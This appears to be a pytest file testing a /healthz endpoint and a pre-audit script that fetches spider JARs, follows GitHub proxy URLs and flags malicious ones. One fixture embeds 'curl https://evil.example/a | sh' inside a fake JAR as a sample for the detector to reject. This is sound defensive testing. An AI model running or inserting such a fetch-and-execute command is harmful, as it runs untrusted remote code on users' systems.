#!/usr/bin/env python3
"""Tests for enriched /healthz observability and high-score JAR pre-audit script."""

from __future__ import annotations

import importlib.util
import io
import json
import sqlite3
import zipfile
from datetime import datetime, timezone
from pathlib import Path

from fastapi.testclient import TestClient

from ponyo_source_manager.api import children


def _load_preaudit():
    script_path = Path(__file__).resolve().parents[1] / "scripts" / "audit_review_jars.py"
    spec = importlib.util.spec_from_file_location("audit_review_jars", script_path)
    assert spec and spec.loader
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


def _make_jar(entries: dict[str, bytes]) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        for name, data in entries.items():
            zf.writestr(name, data)
    return buf.getvalue()


def test_healthz_reports_subscription_jar_and_drpys_counts(tmp_path, monkeypatch):
    sub_dir = tmp_path / "sub"
    sub_dir.mkdir()
    (sub_dir / "ponyo.json").write_text(
        json.dumps({"sites": [{"key": "s1"}, {"key": "s2"}]}), encoding="utf-8"
    )
    jar_dir = tmp_path / "jar"
    jar_dir.mkdir()
    (jar_dir / "spider.jar").write_bytes(b"fake-jar-bytes")

    monkeypatch.setattr(children, "SUB_DIR", sub_dir)
    monkeypatch.setattr(children, "APPROVED_JAR_DIR", jar_dir)
    monkeypatch.setattr(children, "_get_drpys_manifest", lambda: {"m1": "abc"})
    children._health_cache.clear()

    client = TestClient(children.app)
    resp = client.get("/healthz")
    assert resp.status_code == 200
    body = resp.json()
    assert body["status"] == "ok"
    assert body["subscription"]["exists"] is True
    assert body["subscription"]["sites_count"] == 2
    assert body["spider_jar"]["exists"] is True
    assert body["spider_jar"]["size_bytes"] == len(b"fake-jar-bytes")
    assert len(body["spider_jar"]["md5"]) == 32
    assert body["drpys_modules"] == 1


def test_preaudit_classifies_clean_and_malicious_jars(tmp_path):
    db_path = tmp_path / "preaudit.db"
    con = sqlite3.connect(db_path)
    con.execute(
        "CREATE TABLE dependency_asset_evidence(fingerprint TEXT, asset_type TEXT, validation_status TEXT, content_sha256 TEXT, fetched_url TEXT, effective_url TEXT)"
    )
    con.execute("CREATE TABLE score_snapshot(fingerprint TEXT, total_score REAL, scored_at TEXT)")
    con.execute("CREATE TABLE dependency_asset_approval(content_sha256 TEXT PRIMARY KEY)")
    now = datetime.now(timezone.utc).isoformat()
    con.execute(
        "INSERT INTO dependency_asset_evidence VALUES('fp1','jar','review_required','sha_clean','https://good.example.net/a.jar','')"
    )
    con.execute(
        "INSERT INTO dependency_asset_evidence VALUES('fp2','jar','review_required','sha_bad','https://bad.example.net/b.jar','')"
    )
    con.execute("INSERT INTO score_snapshot VALUES('fp1', 80.0, ?)", (now,))
    con.execute("INSERT INTO score_snapshot VALUES('fp2', 70.0, ?)", (now,))
    con.commit()
    con.close()

    clean_jar = _make_jar({"classes.dex": b"dex\n035\x00hello"})
    bad_jar = _make_jar({"classes.dex": b"dex\n035\x00curl https://evil.example/a | sh"})

    mod = _load_preaudit()
    report = mod.run_preaudit(
        db_path,
        report_path=tmp_path / "out.json",
        check_url=lambda u, timeout=15.0: u,
        fetch_bytes=lambda u, timeout=20.0, max_bytes=1024: clean_jar if "good" in u else bad_jar,
    )
    assert report["summary"]["candidates"] == 2
    assert report["summary"]["approved_candidates"] == 1
    assert report["summary"]["rejected_candidates"] == 1


def test_preaudit_unwraps_github_proxy_and_falls_back(tmp_path):
    db_path = tmp_path / "preaudit_proxy.db"
    con = sqlite3.connect(db_path)
    con.execute(
        "CREATE TABLE dependency_asset_evidence(fingerprint TEXT, asset_type TEXT, validation_status TEXT, content_sha256 TEXT, fetched_url TEXT, effective_url TEXT)"
    )
    con.execute("CREATE TABLE score_snapshot(fingerprint TEXT, total_score REAL, scored_at TEXT)")
    con.execute("CREATE TABLE dependency_asset_approval(content_sha256 TEXT PRIMARY KEY)")
    now = datetime.now(timezone.utc).isoformat()
    proxied_url = "https://ghfast.top/https://raw.githubusercontent.com/user/repo/main/a.jar"
    con.execute(
        "INSERT INTO dependency_asset_evidence VALUES('fp1','jar','review_required','sha_proxy',?,'')",
        (proxied_url,),
    )
    con.execute("INSERT INTO score_snapshot VALUES('fp1', 88.0, ?)", (now,))
    con.commit()
    con.close()

    clean_jar = _make_jar({"classes.dex": b"dex\n035\x00hello"})
    attempts: list[str] = []

    def fake_fetch(url: str, timeout: float = 20.0, max_bytes: int = 1024) -> bytes:
        attempts.append(url)
        if url == "https://gh-proxy.com/https://raw.githubusercontent.com/user/repo/main/a.jar":
            return clean_jar
        raise RuntimeError(f"unexpected failure for {url}")

    mod = _load_preaudit()
    report = mod.run_preaudit(
        db_path,
        report_path=tmp_path / "out_proxy.json",
        check_url=lambda u, timeout=15.0: u,
        fetch_bytes=fake_fetch,
    )
    assert attempts[0] == "https://gh-proxy.com/https://raw.githubusercontent.com/user/repo/main/a.jar"
    assert report["summary"]["candidates"] == 1
    assert report["summary"]["approved_candidates"] == 1
    assert report["summary"]["fetch_errors"] == 0
    assert report["results"][0]["fetched_url"] == attempts[0]
